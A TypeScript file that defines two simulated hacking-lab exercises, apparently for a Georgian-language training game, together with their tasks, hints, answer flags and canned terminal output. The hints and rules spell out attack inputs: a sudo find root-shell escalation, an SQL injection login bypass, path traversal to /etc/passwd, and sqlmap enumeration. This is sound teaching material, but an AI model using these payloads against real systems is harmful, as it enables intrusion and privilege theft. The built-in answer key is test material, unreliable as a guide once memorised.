import type { Lab } from "./types";

export const labLameNest: Lab = {
  id: "lame-nest",
  title: "Lame-Nest",
  difficulty: "მარტივი",
  kind: "Linux · FTP · SSH · sudo",
  ip: "10.10.11.42",
  story:
    "პატარა ქართული სტარტაპის ტესტ-სერვერი. ადმინმა FTP-ზე რაღაც შეიძლება დატოვა... მიზანი: user.txt და root.txt.",
  startCtx: "local",
  prompts: {
    local: "kali@kali:~$",
    ftp_login: "Name (10.10.11.42:kali):",
    ftp: "ftp>",
    ssh_pw: "marko@10.10.11.42's password:",
    ssh: "marko@lamenest:~$",
    root: "root@lamenest:~#",
  },
  intro:
    "სამიზნე: 10.10.11.42\nთქვენ ხართ Kali Linux-ზე. დაიწყეთ სკანირებით (nmap), შემდეგ ენუმერაცია.\nჩაწერეთ `help` ან `hint`.",
  helpText:
    "შესაძლო ინსტრუმენტები ამ ლაბში:\n  nmap, ftp, ssh, ls, cat, whoami, id, pwd, sudo -l, find ...\n  hint  — მინიშნება უახლოეს ამოცანაზე\n  clear — ეკრანის გასუფთავება",
  tasks: [
    { id: "ports", q: "რომელი სამი TCP პორტია ღია? (მძიმეებით, მაგ. 1,2,3)", answer: ["21,22,80", "21, 22, 80", "21,22,80"], hint: "გაუშვი nmap -sC -sV 10.10.11.42", xp: 10 },
    { id: "ftp", q: "რომელი სერვისი იძლევა ანონიმურ შესვლას?", answer: ["ftp"], hint: "nmap-ის სკრიპტებმა 21 პორტზე რაღაც მიუთითა.", xp: 10 },
    { id: "pass", q: "რა არის marko-ს პაროლი?", answer: ["marko#2019"], hint: "ftp-ში შედი anonymous-ით და გადმოიწერე ფაილები (get).", xp: 15 },
    { id: "user", q: "user.txt flag?", answer: ["geo{ftp_anon_is_dangerous}"], hint: "ssh marko@10.10.11.42, შემდეგ cat user.txt", xp: 20 },
    { id: "sudo", q: "რომელი პროგრამის გაშვება შეუძლია marko-ს root-ის სახელით პაროლის გარეშე?", answer: ["find", "/usr/bin/find"], hint: "sudo -l", xp: 15 },
    { id: "root", q: "root.txt flag?", answer: ["geo{find_exec_gives_root}"], hint: "GTFOBins: sudo find . -exec /bin/sh \\; -quit", xp: 30 },
  ],
  rules: [
    // local
    {
      ctx: ["local"],
      re: /^nmap\b.*10\.10\.11\.42/,
      out: `Starting Nmap 7.94 ( https://nmap.org ) at 2026-11-22 20:41 UTC
Nmap scan report for 10.10.11.42
Host is up (0.041s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 0        0              97 Nov 12 09:20 notes.txt
|_-rw-r--r--    1 0        0            1024 Nov 12 09:21 backup.zip
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Lame-Nest | Coming Soon
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 7.84 seconds`,
    },
    {
      ctx: ["local"],
      re: /^ftp\s+10\.10\.11\.42$/,
      out: `Connected to 10.10.11.42.
220 (vsFTPd 3.0.3)`,
      goto: "ftp_login",
    },
    { ctx: ["local"], re: /^ls(\s+-la?)?$/, need: ["got_notes"], out: "notes.txt" },
    { ctx: ["local"], re: /^ls(\s+-la?)?$/, out: "" },
    {
      ctx: ["local"],
      re: /^cat\s+notes\.txt$/,
      need: ["got_notes"],
      out: "Marko, ssh-ის დროებითი პაროლია Marko#2019. შეცვალე სანამ გაუშვებთ production-ში!\n- ადმინი",
    },
    { ctx: ["local"], re: /^cat\s+/, out: "cat: ფაილი ვერ მოიძებნა" },
    { ctx: ["local"], re: /^ssh\s+marko@10\.10\.11\.42$/, out: "", goto: "ssh_pw" },
    {
      ctx: ["local"],
      re: /^ssh\s+\w+@10\.10\.11\.42$/,
      out: "Permission denied (publickey,password).",
    },
    { ctx: ["local"], re: /^whoami$/, out: "kali" },
    // ftp
    { ctx: ["ftp_login"], re: /^(anonymous|ftp)$/i, out: "331 Please specify the password.\n230 Login successful.\nRemote system type is UNIX.\nUsing binary mode to transfer files.", goto: "ftp" },
    { ctx: ["ftp_login"], re: /.*/, out: "530 Login incorrect.\nLogin failed.", goto: "local" },
    { ctx: ["ftp"], re: /^(ls|dir)$/, out: `200 PORT command successful.
150 Here comes the directory listing.
-rw-r--r--    1 0        0              97 Nov 12 09:20 notes.txt
-rw-r--r--    1 0        0            1024 Nov 12 09:21 backup.zip
226 Directory send OK.` },
    { ctx: ["ftp"], re: /^get\s+notes\.txt$/, out: `local: notes.txt remote: notes.txt
150 Opening BINARY mode data connection for notes.txt (97 bytes).
226 Transfer complete.
97 bytes received.`, set: ["got_notes"] },
    { ctx: ["ftp"], re: /^get\s+backup\.zip$/, out: "550 Failed to open file.\n(დაშიფრული არქივია, ამ ლაბში საჭირო არ არის)" },
    { ctx: ["ftp"], re: /^(bye|exit|quit)$/, out: "221 Goodbye.", goto: "local" },
    { ctx: ["ftp"], re: /^pwd$/, out: '257 "/" is the current directory' },
    // ssh
    {
      ctx: ["ssh_pw"],
      re: /^Marko#2019$/,
      out: `Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.4.0-170-generic x86_64)
Last login: Sun Nov 22 18:05:11 2026 from 10.10.14.7`,
      goto: "ssh",
    },
    { ctx: ["ssh_pw"], re: /.*/, out: "Permission denied, please try again.", goto: "local" },
    { ctx: ["ssh"], re: /^whoami$/, out: "marko" },
    { ctx: ["ssh"], re: /^id$/, out: "uid=1001(marko) gid=1001(marko) groups=1001(marko)" },
    { ctx: ["ssh"], re: /^pwd$/, out: "/home/marko" },
    { ctx: ["ssh"], re: /^ls(\s+-la?)?$/, out: "user.txt" },
    { ctx: ["ssh"], re: /^cat\s+user\.txt$/, out: "GEO{ftp_anon_is_dangerous}" },
    { ctx: ["ssh"], re: /^cat\s+\/root\/root\.txt$/, out: "cat: /root/root.txt: Permission denied" },
    { ctx: ["ssh"], re: /^sudo\s+-l$/, out: `Matching Defaults entries for marko on lamenest:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin

User marko may run the following commands on lamenest:
    (root) NOPASSWD: /usr/bin/find` },
    { ctx: ["ssh"], re: /^sudo\s+find\b.*-exec\s+\/bin\/(ba)?sh/, out: "# ", goto: "root" },
    { ctx: ["ssh"], re: /^(exit|logout)$/, out: "logout\nConnection to 10.10.11.42 closed.", goto: "local" },
    // root
    { ctx: ["root"], re: /^whoami$/, out: "root" },
    { ctx: ["root"], re: /^id$/, out: "uid=0(root) gid=0(root) groups=0(root)" },
    { ctx: ["root"], re: /^pwd$/, out: "/home/marko" },
    { ctx: ["root"], re: /^ls\s+(-la?\s+)?\/root$/, out: "root.txt  snap" },
    { ctx: ["root"], re: /^cat\s+\/root\/root\.txt$/, out: "GEO{find_exec_gives_root}" },
    { ctx: ["root"], re: /^(exit|logout)$/, out: "", goto: "ssh" },
  ],
};

export const labBorjomi: Lab = {
  id: "borjomi-shop",
  title: "Borjomi Shop",
  difficulty: "მარტივი",
  kind: "Web · SQLi · LFI",
  ip: "10.10.11.58",
  story:
    "ონლაინ მაღაზია ახლახან გაიშვა. დეველოპერმა ყველაფერი სწრაფად გააკეთა. იპოვეთ ფარული ადმინ-პანელი და ისარგებლეთ ვებ-სისუსტეებით.",
  startCtx: "local",
  prompts: { local: "kali@kali:~$" },
  intro:
    "სამიზნე: http://10.10.11.58\nხელსაწყოები: nmap, curl, gobuster, sqlmap.\nჩაწერეთ `help` ან `hint`.",
  helpText:
    "სცადეთ:\n  nmap -sC -sV 10.10.11.58\n  curl http://10.10.11.58/robots.txt\n  gobuster dir -u http://10.10.11.58 -w /usr/share/wordlists/dirb/common.txt\n  curl -X POST http://10.10.11.58/login -d \"user=admin&pass=x\"\n  sqlmap -u \"http://10.10.11.58/api/products?id=1\" --dbs",
  tasks: [
    { id: "robots", q: "რომელ დამალულ გზას ასახელებს robots.txt (admin-თან დაკავშირებული)?", answer: ["/admin-panel", "admin-panel"], hint: "curl http://10.10.11.58/robots.txt", xp: 10 },
    { id: "vuln", q: "რომელი სისუსტე აქვს /login ფორმას? (ორი-სამი ასო ან სახელი)", answer: ["sqli", "sql injection", "sql-injection", "sqlinjection"], hint: "სცადე ' სიმბოლო user ველში, ან ' OR 1=1-- -", xp: 15 },
    { id: "admin", q: "admin-panel-ის პირველი flag?", answer: ["geo{sqli_opens_the_admin_door}"], hint: "შედი SQLi-თ, აიღე cookie და გახსენი /admin-panel -b \"session=...\"", xp: 25 },
    { id: "param", q: "რომელ პარამეტრში არის path traversal export-ის გვერდზე?", answer: ["file"], hint: "ადმინ-პანელი აჩვენებს ბმულს export?file=...", xp: 10 },
    { id: "user", q: "რა მომხმარებელი ჩანს /etc/passwd-ში (shop-ის ანგარიში)?", answer: ["shopadmin"], hint: "file=../../../../etc/passwd", xp: 15 },
    { id: "final", q: "საბოლოო flag (home დირექტორიიდან)?", answer: ["geo{path_traversal_reads_everything}"], hint: "file=../../../../home/shopadmin/flag.txt", xp: 30 },
  ],
  rules: [
    {
      re: /^nmap\b.*10\.10\.11\.58/,
      out: `Starting Nmap 7.94 ( https://nmap.org ) at 2026-11-22 20:44 UTC
Nmap scan report for 10.10.11.58
Host is up (0.038s latency).
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Borjomi Shop - ნატურალური წყალი
| http-robots.txt: 2 disallowed entries
|_/admin-panel /backup

Nmap done: 1 IP address (1 host up) scanned in 6.12 seconds`,
    },
    {
      re: /^curl\b(?!.*(-X|-d|--data|-b)).*10\.10\.11\.58\/robots\.txt$/,
      out: "User-agent: *\nDisallow: /admin-panel\nDisallow: /backup",
    },
    {
      re: /^gobuster\s+dir\b.*10\.10\.11\.58/,
      out: `===============================================================
Gobuster v3.6
===============================================================
[+] Url:            http://10.10.11.58
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
===============================================================
/admin-panel          (Status: 302) [Size: 0] [--> /login]
/api                  (Status: 200) [Size: 142]
/backup               (Status: 403) [Size: 153]
/login                (Status: 200) [Size: 1480]
/robots.txt           (Status: 200) [Size: 49]
/uploads              (Status: 301) [Size: 178] [--> /uploads/]
===============================================================
Finished`,
    },
    {
      re: /^curl\b(?!.*(-X|-d|--data|-b)).*10\.10\.11\.58\/?$/,
      out: `<!DOCTYPE html>
<html><head><title>Borjomi Shop</title></head>
<body>
<h1>ბორჯომი - ნატურალური მინერალური წყალი</h1>
<a href="/api/products?id=1">პროდუქტი #1</a> | <a href="/login">შესვლა</a>
<!-- TODO: წაშალე /backup სანამ production-ზე გავიდეთ -->
</body></html>`,
    },
    {
      re: /^curl\b(?!.*(-X|-d|--data|-b)).*10\.10\.11\.58\/login\/?$/,
      out: `<form method="POST" action="/login">
  <input name="user"><input name="pass" type="password">
  <button>შესვლა</button>
</form>`,
    },
    {
      re: /^curl\b(?!.*(-X|-d|--data|-b)).*10\.10\.11\.58\/api\/products\?id=1$/,
      out: '{"id":1,"name":"ბორჯომი 0.5ლ","price":1.8}',
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/login)(?=.*(-d|--data)).*((\bor\b)\s*'?1'?\s*=\s*'?1|admin'\s*(--|#))/i,
      out: `HTTP/1.1 302 Found
Location: /admin-panel
Set-Cookie: session=a8f3c1d9; Path=/; HttpOnly
(სერვერმა დაგაშვა როგორც: admin)`,
      set: ["sqli_done"],
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/login)(?=.*(-d|--data))/,
      out: "HTTP/1.1 200 OK\nშეცდომა: არასწორი მომხმარებელი ან პაროლი",
    },
    {
      re: /^sqlmap\b.*10\.10\.11\.58\/api\/products\?id=1.*--dbs/,
      out: `[INFO] testing connection to the target URL
[INFO] GET parameter 'id' is vulnerable (boolean-based blind, UNION query)
[INFO] the back-end DBMS is MySQL
available databases [3]:
[*] information_schema
[*] shop
[*] mysql`,
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/admin-panel\/export\?file=(\.\.\/)+etc\/passwd)(?=.*session=a8f3c1d9)/,
      out: `root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
shopadmin:x:1000:1000:Shop Admin:/home/shopadmin:/bin/bash`,
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/admin-panel\/export\?file=(\.\.\/)+home\/shopadmin\/flag\.txt)(?=.*session=a8f3c1d9)/,
      out: "GEO{path_traversal_reads_everything}",
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/admin-panel\/export\?file=report\.pdf)(?=.*session=a8f3c1d9)/,
      out: "%PDF-1.4 ... (ბინარული შიგთავსი)",
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/admin-panel\/export)(?=.*session=a8f3c1d9)/,
      out: "404 - ფაილი ვერ მოიძებნა",
    },
    {
      re: /^curl\b(?=.*10\.10\.11\.58\/admin-panel\/?(\s|"|'|$))(?=.*session=a8f3c1d9)/,
      out: `<h1>Admin Panel</h1>
<p>Flag: GEO{sqli_opens_the_admin_door}</p>
<a href="/admin-panel/export?file=report.pdf">ანგარიშის ექსპორტი</a>`,
    },
    {
      re: /^curl\b.*10\.10\.11\.58\/admin-panel/,
      out: "HTTP/1.1 302 Found\nLocation: /login",
    },
  ],
};
